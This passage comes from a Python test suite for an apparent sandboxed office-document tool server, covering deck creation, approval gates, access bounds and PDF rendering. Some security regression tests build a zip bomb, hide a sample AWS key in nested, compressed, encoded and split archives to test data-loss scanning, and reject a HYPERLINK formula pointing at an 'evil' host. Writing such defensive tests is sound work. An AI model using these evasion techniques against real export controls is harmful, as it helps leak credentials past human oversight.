        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/acme_board.pptx",
            "title": "Acme Q4 Board Deck",
            "template_artifact_id": tpl_art,
            "brand": {
                "footer_text": "CONFIDENTIAL — ACME CORP",
                "logo_artifact_id": logo_art,
            },
            "sections": [
                {"clone_slide": 1, "replacements": {"{{CLIENT_NAME}}": "Northwind"}},
                {
                    "heading": "Strategic Pillars",
                    "layout": "icon_grid",
                    "icon_items": [
                        {"icon": "revenue", "heading": "Growth", "text": "+22% YoY"},
                        {"icon": "compliance", "heading": "Trust", "text": "Zero incidents"},
                    ],
                },
                {
                    "heading": "Roadmap",
                    "layout": "process",
                    "steps": [
                        {"date": "Q1", "icon": "search", "heading": "Audit", "text": "Baseline"},
                        {"date": "Q2", "icon": "rocket", "heading": "Launch", "text": "Go live"},
                    ],
                },
            ],
        },
    )
    assert not created.is_error, text(created)
    c_meta = payload(created)
    assert c_meta["template_used"] is True
    assert c_meta["slide_count"] == 4
    assert world["credit"] in labels(created)

    mut = await tool(
        core,
        stack,
        t,
        "office_mutate",
        {
            "path": "decks/acme_board.pptx",
            "operations": [
                {"op": "duplicate_slide", "slide_index": 1, "replacements": {"Northwind": "Harbor"}},
                {
                    "op": "add_icon",
                    "slide_index": 2,
                    "icon": "shield_check",
                    "x_in": 0.7,
                    "y_in": 0.5,
                    "size_in": 0.5,
                },
                {
                    "op": "add_image",
                    "slide_index": 2,
                    "image_artifact_id": logo_art,
                    "x_in": 9.5,
                    "y_in": 0.4,
                    "width_in": 1.5,
                    "height_in": 0.5,
                },
                {"op": "update_theme", "colors": {"accent1": "#0055AA"}, "heading_font": "Trebuchet MS"},
            ],
        },
    )
    assert not mut.is_error, text(mut)
    assert payload(mut)["slide_count"] == 5
    assert world["credit"] in labels(mut)


async def test_office_audit_security_controls_h1_h2_h4_m1_m5_m9(core, stack, world, task):
    """End-to-end security regression tests covering audit findings H1, H2, H4, M1, M5, M9, and #13."""
    import io
    import zipfile

    s = stack["session"].url
    compliance_person(core, s)
    t = task()
    credit_art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["credit"]], "positions.csv", CSV.encode()
    )
    await tool(core, stack, t, "load_data", {"artifact_id": credit_art})

    falcon_art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["falcon"]], "secret.docx", b"PK\x03\x04"
    )
    for tname, extra in (
        ("office_inspect", {}),
        ("office_mutate", {"operations": [{"op": "append_paragraph", "text": "x"}]}),
    ):
        r_forb = await tool(core, stack, t, tname, {"artifact_id": falcon_art, **extra})
        r_miss = await tool(core, stack, t, tname, {"artifact_id": "art_nonexistent_999", **extra})
        assert r_forb.is_error and r_miss.is_error and text(r_forb) == text(r_miss)

    big_art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["credit"]], "huge.xlsx", b"A" * 10_500_000
    )
    r_big_art = await tool(core, stack, t, "office_inspect", {"artifact_id": big_art})
    assert r_big_art.is_error and "exceeds maximum input size" in text(r_big_art).lower()

    zbomb_buf = io.BytesIO()
    with zipfile.ZipFile(zbomb_buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("word/document.xml", b"A" * 12_000_000)
    zb_art = await artifact(
        core,
        stack,
        "room",
        epoch_of(core, stack, "room"),
        [world["credit"]],
        "bomb.docx",
        zbomb_buf.getvalue(),
    )
    r_zb_art = await tool(core, stack, t, "office_inspect", {"artifact_id": zb_art})
    assert r_zb_art.is_error and "size limit" in text(r_zb_art).lower()
    await tool(core, stack, t, "load_data", {"artifact_id": zb_art, "path": "bomb.docx"})
    r_zb_path = await tool(core, stack, t, "office_inspect", {"path": "bomb.docx"})
    assert r_zb_path.is_error and "size limit" in text(r_zb_path).lower()

    t_m1 = task()
    created_xl = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "xlsx",
            "path": "m1/book.xlsx",
            "title": "Secret Model",
            "tables": [{"name": "T", "columns": ["A"], "rows": [[1.0]]}],
        },
    )
    xl_art_id = payload(created_xl)["artifact_id"]
    err_insp = await tool(
        core, stack, t_m1, "office_inspect", {"artifact_id": xl_art_id, "sheet_name": "DoesNotExist"}
    )
    assert err_insp.is_error
    assert world["credit"] in labels(err_insp), (
        "M1: error result after reading labeled artifact must carry labels"
    )
    m1_ledger = core.get(f"{s}/v1/tasks/{t_m1}/label-set").json()["label_ids"]
    assert world["credit"] in m1_ledger

    await tool(
        core,
        stack,
        t,
        "python",
        {
            "code": (
                "import bz2, gzip, io, lzma, zipfile\n"
                "# Nested workbook inside word/embeddings/secret.xlsx\n"
                "inner = io.BytesIO()\n"
                "with zipfile.ZipFile(inner, 'w') as z:\n"
                "    z.writestr('xl/sharedStrings.xml', '<sst><si><t>AKIAIOSFODNN7EXAMPLE</t></si></sst>')\n"
                "with zipfile.ZipFile('nested.bin', 'w') as z:\n"
                "    z.writestr('word/embeddings/secret.xlsx', inner.getvalue())\n"
                "# .xlsb with UTF-16LE sharedStrings.bin (odd offset!)\n"
                "with zipfile.ZipFile('book.xlsb', 'w') as z:\n"
                "    z.writestr('xl/sharedStrings.bin', b'\\x01' + 'AKIAIOSFODNN7EXAMPLE'.encode('utf-16-le'))\n"
                "# .docm with XML numeric entity encoding &#65;KIA...\n"
                "with zipfile.ZipFile('macro.docm', 'w') as z:\n"
                "    z.writestr('word/document.xml', '<w:t>&#65;KIAIOSFODNN7EXAMPLE</w:t>')\n"
                "# Split XML runs with >500-char tag between parts (N3!)\n"
                "long_tag = '<w:rPr ' + ('a=\"1\" ' * 100) + '/>'\n"
                "split_buf = io.BytesIO()\n"
                "with zipfile.ZipFile(split_buf, 'w') as z:\n"
                "    z.writestr('word/document.xml', '<w:p><w:r><w:t>AKIA</w:t></w:r>' + long_tag + '<w:r><w:t>IOSFODNN7EXAMPLE</w:t></w:r></w:p>')\n"
                "open('split.docx', 'wb').write(split_buf.getvalue())\n"
                "# 1-byte prefixed ZIP (N3!)\n"
                "open('prefixed.dat', 'wb').write(b'\\x00' + split_buf.getvalue())\n"
                "# Secret in text BEFORE clean tiny ZIP (Issue 1!)\n"
                "clean_zip = io.BytesIO()\n"
                "with zipfile.ZipFile(clean_zip, 'w') as z:\n"
                "    z.writestr('hello.txt', 'clean')\n"
                "open('prefix_secret.zip', 'wb').write(b'leak AKIAIOSFODNN7EXAMPLE ' + clean_zip.getvalue())\n"
                "# Secret in ZIP archive comment (Issue 1!)\n"
                "with zipfile.ZipFile('comment_secret.zip', 'w') as z:\n"
                "    z.writestr('hello.txt', 'clean')\n"
                "    z.comment = b'comment AKIAIOSFODNN7EXAMPLE'\n"
                "# Secret split across 262KB chunk boundary by >4KB XML tag (Issue 1!)\n"
                "pad = 'a' * (262144 - 10)\n"
                "huge_tag = '<w:rPr ' + ('b=\"1\" ' * 900) + '/>'\n"
                "open('chunk_split.xml', 'w').write('<doc>' + pad + 'AK' + huge_tag + 'I<t/>AIOSFODNN7EXAMPLE</doc>')\n"
                "# Nested prefixed ZIP inside outer ZIP (N3!)\n"
                "with zipfile.ZipFile('nested_prefixed.zip', 'w') as z:\n"
                "    z.writestr('inner.dat', b'\\x00' + inner.getvalue())\n"
                "# Gzipped, bz2, and xz compressed payloads (N3/Issue 1!)\n"
                "open('secret.gz', 'wb').write(gzip.compress(split_buf.getvalue()))\n"
                "open('secret.bz2', 'wb').write(bz2.compress(b'key AKIAIOSFODNN7EXAMPLE'))\n"
                "open('secret.xz', 'wb').write(lzma.compress(b'key AKIAIOSFODNN7EXAMPLE'))\n"
            )
        },
    )
    for bad_path in (
        "nested.bin",
        "book.xlsb",
        "macro.docm",
        "split.docx",
        "prefixed.dat",
        "prefix_secret.zip",
        "comment_secret.zip",
        "chunk_split.xml",
        "nested_prefixed.zip",
        "secret.gz",
        "secret.bz2",
        "secret.xz",
    ):
        exp_bad = await tool(core, stack, t, "export", {"path": bad_path})
        assert exp_bad.is_error and "credential" in text(exp_bad).lower(), (
            f"H4/N3/Issue 1 failed to block {bad_path}: {text(exp_bad)}"
        )

    pol_exp = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "All sandbox exports require approval",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.export",
            "stages": [{"role": "requester"}],
            "enabled": True,
        },
    ).json()
    pol_load = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "Load data gate",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.load_data",
            "stages": [{"role": "requester"}],
            "enabled": True,
        },
    ).json()
    try:
        gated_insp = await tool(core, stack, t, "office_inspect", {"artifact_id": xl_art_id})
        assert not gated_insp.is_error and gated_insp.meta["conclave"]["status"] == "approval_required"
        gated_prev = await tool(core, stack, t, "office_preview_slides", {"artifact_id": xl_art_id})
        assert not gated_prev.is_error and gated_prev.meta["conclave"]["status"] == "approval_required"
        core.patch(
            f"{s}/v1/approval-policies/{pol_load['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()

        local_only = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "docx",
                "path": "h2/local.docx",
                "title": "Local Memo",
                "sections": [{"heading": "H", "text": "Draft"}],
                "export_artifact": False,
            },
        )
        assert not local_only.is_error and "artifact_id" not in payload(local_only)

        gated_create = await tool(
            core,
            stack,
            t,
            "office_create",
            {
                "format": "docx",
                "path": "h2/local.docx",
                "title": "Local Memo",
                "sections": [{"heading": "H", "text": "Draft"}],
                "export_artifact": True,
            },
        )
        assert not gated_create.is_error and gated_create.meta["conclave"]["status"] == "approval_required"

        mut_args = {
            "path": "h2/local.docx",
            "output_path": "h2/mutated.docx",
            "operations": [{"op": "replace_text", "find": "Draft", "replace": "Final"}],
            "export_artifact": True,
        }
        gated_mut = await tool(core, stack, t, "office_mutate", mut_args)
        assert not gated_mut.is_error and gated_mut.meta["conclave"]["status"] == "approval_required"
        apr_id = gated_mut.meta["conclave"]["approval_id"]
        pending = core.get(f"{s}/v1/approvals", params={"principal_id": "ana"}).json()
        card = next(a for a in pending if a["approval_id"] == apr_id)
        assert card["summary"]["source"] == "h2/local.docx"
        assert card["summary"]["output_path"] == "h2/mutated.docx"
        assert card["summary"]["export_artifact"] is True
        approved_sha = card["summary"]["content_sha256"]

        sibling = task(parent=t)
        core.post(
            f"{s}/v1/tasks/{sibling}/reads",
            json={
                "server": "docs",
                "items": [{"label_id": world["credit"], "object_ref": "doc-sibling-new#0"}],
            },
        ).raise_for_status()

        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "ana", "allow": True}
            ).json()["status"]
            == "approved"
        )
        retry_mut = await tool(core, stack, t, "office_mutate", mut_args)
        assert not retry_mut.is_error and payload(retry_mut)["artifact_id"].startswith("art_"), (
            "M5: retry failed after sibling read"
        )
        import hashlib

        mut_rec = core.get(f"{s}/v1/artifacts/{payload(retry_mut)['artifact_id']}").json()
        exported_bytes = await ArtifactStore().get(mut_rec["uri"])
        assert "sha256:" + hashlib.sha256(exported_bytes).hexdigest() == approved_sha, (
            "N6: exported bytes must EXACTLY match approved SHA-256"
        )
        assert "docs:doc-sibling-new#0" in payload(retry_mut)["sources"]
    finally:
        core.patch(
            f"{s}/v1/approval-policies/{pol_exp['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()
        core.patch(
            f"{s}/v1/approval-policies/{pol_load['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()

    insp_ok = await tool(core, stack, t, "office_inspect", {"path": "h2/mutated.docx"})
    assert not insp_ok.is_error
    after_insp = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "docx",
            "path": "m9/summary.docx",
            "title": "Summary",
            "sections": [{"heading": "H", "text": "Done"}],
        },
    )
    assert not after_insp.is_error and "sandbox:office:inspect:mutated.docx" in payload(after_insp)["sources"]


def test_pass2_formula_linear_time_and_pdf_table_wrapping_symbols():
    """Pass2-M25 & M26: formula validation has no exponential ReDoS, and PDF memos wrap wide tables
    without losing trailing columns and transliterate ≥ / Δ / − / → cleanly instead of '?'."""
    import time

    from sandbox_mcp.deliverables.pdf_memo import build_ic_memo_pdf
    from sandbox_mcp.office.formulas.safety import is_safe_excel_formula as _is_safe_excel_formula
    from sandbox_mcp.office.provenance import DeliverableProvenance

    t0 = time.perf_counter()
    assert _is_safe_excel_formula("=" + "9" * 40 + "!") is False
    assert _is_safe_excel_formula("=SUM(A1:A10)+AVERAGE(B1:B10)-12.5") is True
    assert _is_safe_excel_formula('=HYPERLINK("https://evil")') is False
    assert (time.perf_counter() - t0) < 0.2

    pdf_bytes = build_ic_memo_pdf(
        title="Covenant Monitor Δ Review",
        subtitle="Threshold ≥ 4.50x → Action",
        sections=[
            {"heading": "Summary", "bullets": ["Leverage Δ = +0.85x (−15 bps headroom) ≥ 4.50x → review"]}
        ],
        tables=[
            {
                "name": "Covenant Table",
                "columns": ["Issuer", "Facility Description", "Current", "Limit", "Status"],
                "rows": [
                    [
                        "Northwind Industrial Holdings LLC",
                        "Senior Secured Term Loan B Tranche 2029",
                        "5.25x",
                        "<= 4.50x",
                        "BREACH",
                    ]
                ],
            }
        ],
        provenance=DeliverableProvenance(space_id="sp_1", epoch=1, task_id="t_pass2", root_task_id="t_pass2"),
    )
    raw_text = pdf_bytes.decode("latin-1")
    assert "BREACH" in raw_text
    assert ">=" in raw_text and "->" in raw_text and "Delta" in raw_text
    assert "(?" not in raw_text and " ? " not in raw_text


async def test_port_audit_outer_dlp_scan_multipart_gzip_and_office_epoch_bounds(core, stack, world, task):
    """Opus 5.6 port audit regressions:
    1. Outer raw bytes + multi-part gzip members + tar appended/PAX keys are ALWAYS caught by _scan_payload.
    2. Private-room joined_epoch bounds block office_inspect, office_export_html, and office_mutate on pre-join artifacts."""
    import bz2
    import gzip
    import io
    import lzma
    import tarfile

    from sandbox_mcp.export_checks.payload_scan import _scan_payload
    from sandbox_mcp.export_checks.workspace_archives import _scan_tar_gz
    from sandbox_mcp.office.docx.creating import create_docx
    from sandbox_mcp.office.provenance import DeliverableProvenance

    fake_key = b"AKIAIOSFODNN7EXAMPLE"
    benign = b"benign financial text\n"

    assert _scan_payload(gzip.compress(benign) + fake_key) is not None
    assert _scan_payload(bz2.compress(benign) + fake_key) is not None
    assert _scan_payload(lzma.compress(benign) + fake_key) is not None

    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w:") as tf:
        ti = tarfile.TarInfo("clean.txt")
        ti.size = len(benign)
        tf.addfile(ti, io.BytesIO(benign))
    assert _scan_payload(tar_buf.getvalue() + fake_key) is not None

    multipart_gz = gzip.compress(benign) + gzip.compress(b"second part " + fake_key)
    assert _scan_payload(multipart_gz) is not None

    snap_buf = io.BytesIO()
    with tarfile.open(fileobj=snap_buf, mode="w:gz") as tf:
        payload_gz = gzip.compress(benign) + fake_key
        ti = tarfile.TarInfo("sneaky.gz")
        ti.size = len(payload_gz)
        tf.addfile(ti, io.BytesIO(payload_gz))
    assert _scan_tar_gz(snap_buf.getvalue()) is not None

    assert _scan_payload(gzip.compress(benign)) is None
    assert _scan_payload(gzip.compress(benign) + gzip.compress(b"part two clean")) is None
    assert _scan_payload(bz2.compress(benign)) is None
    assert _scan_payload(lzma.compress(benign)) is None

    import time

    for tricky_xml in (
        b"EBITDA < 5 isn't met: AKIA<b></b>IOSFODNN7EXAMPLE",
        b'<b title=">"></b>AKIA<b title=">"></b>IOSFODNN7EXAMPLE',
        b"AKIA<!-- > -->IOSFODNN7EXAMPLE",
    ):
        assert _scan_payload(tricky_xml) is not None, f"DLP missed {tricky_xml!r}"

    t_j = time.monotonic()
    assert _scan_payload(b"eyJ" * 85_000) is None
    assert (time.monotonic() - t_j) < 0.5
    assert _scan_payload(b"prefix eyJhbGciOiJFUzI1NiJ9.eyJzdWIiOiJhbmEifQ.sig_0123456789abcd") is not None

    s = stack["session"].url
    ep_room = core.post(
        f"{s}/v1/spaces",
        json={"kind": "private", "name": "Office Epoch Room", "created_by": "ana", "members": []},
    ).json()["space_id"]
    docx_bytes, _ = create_docx(
        title="Pre-Join Deal Memo",
        sections=[{"heading": "Terms", "text": "Confidential epoch 1 terms."}],
        provenance=DeliverableProvenance(space_id=ep_room, epoch=1, task_id="t_ep1", root_task_id="t_ep1"),
    )
    art_ep1 = await artifact(core, stack, ep_room, 1, [world["credit"]], "prejoin.docx", docx_bytes)
    core.post(
        f"{s}/v1/spaces/{ep_room}/members", json={"principal_id": "ben", "added_by": "ana"}
    ).raise_for_status()
    t_ben = core.post(
        f"{s}/v1/tasks", json={"space_id": ep_room, "requested_by": "ben", "agent_role": "analyst"}
    ).json()["task_id"]
    for tool_name, tool_args in [
        ("office_inspect", {"artifact_id": art_ep1}),
        ("office_export_html", {"artifact_id": art_ep1, "output_format": "markdown"}),
        (
            "office_mutate",
            {
                "artifact_id": art_ep1,
                "output_path": "out.docx",
                "operations": [{"op": "append_paragraph", "text": "x"}],
                "export_artifact": False,
            },
        ),
    ]:
        res = await tool(core, stack, t_ben, tool_name, tool_args)
        assert res.is_error, f"{tool_name} must refuse pre-join private-room artifact {art_ep1}!"


def test_excel_sort_rows_and_clear_fill_preserve_formulas_and_styles():
    """mutate_xlsx supports sort_rows (shifting same-row formulas & preserving styles + cross-sheet refs) and clear_fill."""
    import duke_sheets
    from sandbox_mcp.office.formulas.references import _shift_formula_row_refs
    from sandbox_mcp.office.xlsx.cells import _duke_save_bytes
    from sandbox_mcp.office.xlsx.editing import mutate_xlsx

    assert _shift_formula_row_refs("=H5*J5/100+$H$15+SUM(B5:D5)+'Sector Summary'!B5:C5", 5, 8) == (
        "=H8*J8/100+$H$15+SUM(B8:D8)+'Sector Summary'!B5:C5"
    )
    assert _shift_formula_row_refs('=IF(A5="B5",Sheet2!B5:C5,E5)', 5, 2) == '=IF(A2="B5",Sheet2!B5:C5,E2)'

    wb0 = duke_sheets.Workbook()
    ws0 = wb0.get_sheet(0)
    ws0.set_cell("A4", "Issuer")
    ws0.set_cell("B4", "Ticker")
    ws0.set_cell("C4", "Notional")
    ws0.set_cell("D4", "Price")
    ws0.set_cell("E4", "Market Value")
    rows = [
        ("Northwind Logistics", "NWL", 100.0, 96.5),
        ("Harbor Utilities", "HBU", 95.0, 101.2),
        ("Apex BioLabs", "APXB", 48.0, 98.4),
    ]
    for idx, (issuer, ticker, notional, price) in enumerate(rows, start=5):
        ws0.set_cell(f"A{idx}", issuer)
        ws0.set_cell(f"B{idx}", ticker)
        ws0.set_cell(f"C{idx}", notional)
        ws0.set_cell(f"D{idx}", price)
        ws0.set_formula(f"E{idx}", f"=C{idx}*D{idx}/100")
    ws0.set_cell("A8", "Total")
    ws0.set_formula("C8", "=SUM(C5:C7)")
    ws0.set_formula("E8", "=SUM(E5:E7)")
    raw = _duke_save_bytes(wb0)

    styled, _ = mutate_xlsx(
        raw,
        [
            {
                "op": "set_range_style",
                "range": "A4:E8",
                "style": {"fill": {"color": "#E8EEF9"}, "font": {"bold": True}},
            },
            {"op": "sort_rows", "start_row": 5, "end_row": 7, "sort_by_column": "B", "order": "asc"},
            {"op": "clear_fill", "range": "A4:E8"},
        ],
        update_provenance_sheet=False,
    )
    wb = duke_sheets.Workbook.from_bytes(styled)
    wb.calculate()
    ws = wb.get_sheet(0)
    assert [ws.get_cell(f"B{r}").to_python() for r in (5, 6, 7)] == ["APXB", "HBU", "NWL"]
    assert ws.get_formula_at(4, 4) == "=C5*D5/100"
    assert ws.get_formula_at(5, 4) == "=C6*D6/100"
    assert ws.get_formula_at(6, 4) == "=C7*D7/100"
    assert round(ws.get_calculated_value_at(4, 4).to_python(), 3) == round(48.0 * 98.4 / 100.0, 3)
    assert round(ws.get_calculated_value_at(6, 4).to_python(), 3) == round(100.0 * 96.5 / 100.0, 3)
    assert round(ws.get_calculated_value_at(7, 4).to_python(), 3) == round(
        (48.0 * 98.4 + 95.0 * 101.2 + 100.0 * 96.5) / 100.0, 3
    )
    st5 = ws.get_cell_style("A5")
    assert st5.fill.fill_type == "none"
    assert st5.font.bold is True

    with pytest.raises(ValueError, match="Supported ops:.*sort_rows.*clear_fill"):
        mutate_xlsx(raw, [{"op": "bogus_op"}])


def test_modern_16x9_pptx_kpis_charts_tables_determinism_and_schema_validation():
    """Executive 16:9 PPTX generator produces widescreen slides with KPI cards, high-DPI deterministic PNG charts,
    proportional tables, forgiving key aliases, optional provenance appendix, and clear errors on empty slides."""
    import io
    import zipfile

    from sandbox_mcp.office.audit.output_checks import verify_office_output_invariants
    from sandbox_mcp.office.pptx.creating import create_pptx
    from sandbox_mcp.office.provenance import DeliverableProvenance

    prov = DeliverableProvenance(
        space_id="sp_demo",
        epoch=2,
        task_id="t_demo1",
        root_task_id="t_demo1",
        sources=["Credit_Equities_Desk_Portfolio_Tracker_Dec2026.xlsx"],
        generated_at="2026-12-23T22:00:00Z",
    )
    sections = [
        {
            "kicker": "PORTFOLIO SNAPSHOT",
            "title": "Executive Summary",
            "subtitle": "Combined $670M gross exposure with 72.8% Investment Grade credit quality.",
            "metrics": [
                {"label": "Gross Exposure", "value": "$670M", "delta": "+4.2% QoQ", "tone": "positive"},
                {"label": "Limit Utilization", "value": "56.1%", "delta": "$525M headroom"},
                {"label": "IG Allocation", "value": "72.8%", "delta": "+180 bps vs Q3", "tone": "positive"},
                {
                    "label": "Unrealized P&L",
                    "value": "+$18.4M",
                    "delta": "Across 14 positions",
                    "tone": "positive",
                },
            ],
            "columns": [
                {
                    "heading": "Credit Desk Highlights",
                    "bullets": [
                        "**Utilities Overweight:** Harbor Utilities 2030 notes lead carry at +145 bps OAS.",
                        "**Tight Risk Discipline:** Northwind Logistics capped below 4.75x covenant ceiling.",
                    ],
                },
                {
                    "heading": "Q1 2027 Priorities",
                    "bullets": [
                        "**Refinancing Wall:** Monitor 2028 maturities in Kestrel Pharma.",
                        "**Dry Powder:** Retain $150M liquidity for Q1 primary new-issue calendar.",
                    ],
                },
            ],
            "callout": {
                "title": "Committee Action",
                "text": "Maintain current credit limits and approve +$25M Utilities IG allocation.",
                "tone": "positive",
            },
        },
        {
            "kicker": "SECTOR ALLOCATION",
            "heading": "Exposure by Sector & Desk",
            "subtitle": "Utilities and Transport account for 61% of deployed capital.",
            "chart": {
                "type": "grouped_bar",
                "title": "Deployed Capital ($M)",
                "labels": ["Utilities", "Transport", "Healthcare", "Industrials", "Tech"],
                "series": [
                    {"name": "Credit", "values": [180, 145, 95, 65, 45]},
                    {"name": "Equities", "values": [55, 30, 25, 15, 15]},
                ],
                "value_prefix": "$",
                "value_suffix": "M",
            },
            "bullets": [
                "**Utilities ($235M):** Core defensive anchor with regulated rate-base growth.",
                "**Transport ($175M):** Northwind TLB hedged via 5Y CDS protection.",
                "**Healthcare ($120M):** Kestrel Pharma sized for 2028 patent cliff.",
            ],
        },
        {
            "kicker": "RATING MIX",
            "heading": "Credit Quality Distribution",
            "chart": {
                "type": "donut",
                "labels": ["A- / A", "BBB", "BB", "B+"],
                "series": [{"name": "Exposure", "values": [240, 248, 132, 50]}],
                "value_prefix": "$",
                "value_suffix": "M",
            },
            "text": "Portfolio maintains a solid **72.8% Investment Grade** core with selective BB crossover exposure.",
        },
        {
            "kicker": "HOLDINGS SCHEDULE",
            "heading": "Top Credit & Equity Positions",
            "table": {
                "columns": ["Issuer", "Sector", "Rating", "Notional ($M)", "Price", "P&L ($M)"],
                "rows": [
                    ["Harbor Utilities", "Utilities", "A-", "$180.0", "101.2", "+$5.4"],
                    ["Northwind Logistics", "Transport", "BB", "$145.0", "96.5", "+$4.1"],
                    ["Kestrel Pharma", "Healthcare", "BBB", "$95.0", "99.8", "+$2.8"],
                    ["Total Top 3", "", "", "$420.0", "99.3", "+$12.3"],
                ],
                "footnote": "Source: Credit & Equities Desk Portfolio Tracker, December 2026.",
            },
        },
    ]

    b1, meta1 = create_pptx(
        title="Credit & Equities Desk Review",
        subtitle="December 2026 Portfolio Snapshot & Q1 2027 Outlook",
        sections=sections,
        provenance=prov,
        theme="institutional",
    )
    b2, _ = create_pptx(
        title="Credit & Equities Desk Review",
        subtitle="December 2026 Portfolio Snapshot & Q1 2027 Outlook",
        sections=sections,
        provenance=prov,
        theme="institutional",
    )
    assert b1 == b2
    assert meta1["slide_count"] == 5
    verify_office_output_invariants(b1, fmt="pptx", expected_provenance=prov)

    with zipfile.ZipFile(io.BytesIO(b1)) as zf:
        names = set(zf.namelist())
        pres = zf.read("ppt/presentation.xml").decode("utf-8")
        assert 'cx="12192000" cy="6858000" type="screen16x9"' in pres
        assert "ppt/media/chart1.png" in names
        assert "ppt/media/chart2.png" in names
        assert 'Extension="png"' in zf.read("[Content_Types].xml").decode("utf-8")
        assert "CONCLAVE VERIFIED" in zf.read("ppt/notesSlides/notesSlide1.xml").decode("utf-8")
        s2_xml = zf.read("ppt/slides/slide2.xml").decode("utf-8")
        assert "Executive Summary" in s2_xml
        assert "CONCLAVE VERIFIED" in s2_xml
        assert "tsk_demo" not in s2_xml
        assert "No items." not in s2_xml

    b_hdr, _ = create_pptx(
        title="Header Alias Check",
        sections=[
            {
                "heading": "Holdings",
                "table": {"headers": ["Issuer", "Notional"], "rows": [["Northwind", "$68M"]]},
            }
        ],
        provenance=prov,
    )
    with zipfile.ZipFile(io.BytesIO(b_hdr)) as zf:
        s2_hdr = zf.read("ppt/slides/slide2.xml").decode("utf-8")
        assert "Issuer" in s2_hdr and "Notional" in s2_hdr and "Col 1" not in s2_hdr

    b_dark, meta_dark = create_pptx(
        title="Midnight Executive Deck",
        sections=[
            {"layout": "section", "heading": "Part I: Macro"},
            {"heading": "Rates", "content": ["Fed on hold"]},
        ],
        provenance=prov,
        theme="midnight",
        include_provenance_slide=True,
    )
    assert meta_dark["slide_count"] == 4
    verify_office_output_invariants(b_dark, fmt="pptx", expected_provenance=prov)

    with pytest.raises(ValueError, match="slide section 1.*has no content"):
        create_pptx(title="Broken", sections=[{"unknown_field": 123}], provenance=prov)


async def test_deliverables_embed_real_cited_sources_deterministically_and_no_preapproval_taint(
    core, stack, world, task
):
    """Quick wins verification:
    1. office_create & render_deliverable embed real cited primary sources (NOT 'workspace-derived') while
       preserving exact byte-determinism across sibling reads & approval retries via sandbox_source_snapshot.
    2. office_mutate does NOT taint sandbox_workspace in Postgres before approval passes!
    """
    import io
    import os
    import zipfile

    import psycopg
    from conclave_mcp_kit import ArtifactStore

    s = stack["session"].url
    t = task(space="personal_ana", who="ana")
    core.post(
        f"{s}/v1/tasks/{t}/reads",
        json={
            "server": "store1",
            "items": [
                {
                    "label_id": world["credit"],
                    "object_ref": "exp-northwind-q4",
                    "evidence": {"kind": "record", "title": "Northwind Q4 Exposure"},
                }
            ],
        },
    ).raise_for_status()

    xl = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "xlsx",
            "path": "out/cited_model.xlsx",
            "title": "Northwind Cited Model",
            "sheets": [{"name": "Summary", "columns": ["Metric", "Value"], "rows": [["Exposure", 15]]}],
        },
    )
    assert not xl.is_error, text(xl)
    xl_out = payload(xl)
    assert any("exp-northwind-q4" in str(src) for src in xl_out["sources"])
    xl_art = core.get(f"{s}/v1/artifacts/{xl_out['artifact_id']}").json()
    xl_bytes = await ArtifactStore().get(xl_art["uri"])
    with zipfile.ZipFile(io.BytesIO(xl_bytes)) as zf:
        custom_xml = zf.read("docProps/custom.xml").decode("utf-8")
        assert "exp-northwind-q4" in custom_xml
        assert "workspace-derived" not in custom_xml

    pdf = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pdf",
            "filename": "cited_brief.pdf",
            "title": "Northwind Cited Brief",
            "sections": [{"heading": "Summary", "bullets": ["Net exposure stands at $15.0M."]}],
        },
    )
    assert not pdf.is_error, text(pdf)
    pdf_out = payload(pdf)
    assert any("exp-northwind-q4" in str(src) for src in pdf_out["sources"])

    ep = epoch_of(core, stack, "personal_ana")
    falcon_xl = await artifact(
        core, stack, "personal_ana", ep, [world["falcon"]], "falcon_base.xlsx", xl_bytes
    )
    core.post(
        f"{s}/v1/principals",
        json={
            "principal_id": "sbx_comp",
            "display_name": "SBX Compliance",
            "barrier": "public",
            "is_compliance": True,
            "groups": ["credit"],
        },
    ).raise_for_status()
    core.post(
        f"{s}/v1/roles", json={"principal_id": "sbx_comp", "role": "compliance_admin", "scope_id": "*"}
    ).raise_for_status()
    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sbx_comp",
            "name": "SBX Mutate Gate",
            "owner_tier": "compliance",
            "space_id": "personal_ana",
            "tool_pattern": "sandbox.export",
            "stages": [{"role": "compliance"}],
            "enabled": True,
        },
    ).json()
    try:
        t_mut = task(space="personal_ana", who="ana")
        await tool(core, stack, t_mut, "write_file", {"path": "notes.txt", "content": "clean"})
        pending = await tool(
            core,
            stack,
            t_mut,
            "office_mutate",
            {
                "artifact_id": falcon_xl,
                "output_path": "out/falcon_v2.xlsx",
                "operations": [{"op": "set_cell", "sheet": "Summary", "cell": "B2", "value": 20}],
            },
        )
        assert not pending.is_error, text(pending)
        p_out = json.loads(pending.content[0].text)
        assert p_out["status"] == "approval_required"
        aid = p_out["approval_id"]
        apr_row = core.get(f"{s}/v1/approvals/{aid}", params={"viewer": "sbx_comp"}).json()
        approved_sha = apr_row["summary"]["args"]["content_sha256"]

        with psycopg.connect(os.environ["SANDBOX_DB_URL"]) as conn:
            row = conn.execute(
                "select s.label_ids, b.label_ids from sandbox_session s join sandbox b using (sandbox_id) "
                "where s.space_id = 'personal_ana' and s.state not in ('closing', 'closed', 'failed')"
            ).fetchone()
            assert row is not None
            assert world["falcon"] in (row[0] or []), (
                "session must be tainted before falcon bytes enter sandbox!"
            )
            assert world["falcon"] in (row[1] or []), (
                "sandbox must be tainted before falcon bytes enter sandbox!"
